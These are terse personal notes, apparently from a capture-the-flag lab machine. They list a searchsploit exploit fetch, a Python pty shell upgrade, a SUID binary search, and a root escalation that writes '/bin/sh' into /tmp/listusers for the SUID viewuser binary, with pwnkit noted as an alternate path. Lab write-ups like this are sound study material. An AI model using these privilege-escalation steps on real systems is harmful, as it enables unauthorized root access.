searchsploit -m 3.2.8.1
Remember to run exploit on all app ports : 
shellupgrade :
python -c "import pty;pty.spawn('/bin/bash')"

suid vuln - 

find / -perm -4000 -type f 2>/dev/null

/usr/bin/viewuser                                                                                                                                                                                             

create /tmp/listusers as '/bin/sh' : echo '/bin/sh' > /tmp/listusers
chmod +x /tmp/listusers

👉 `viewuser` was intended path  
👉 `pwnkit` was alternate path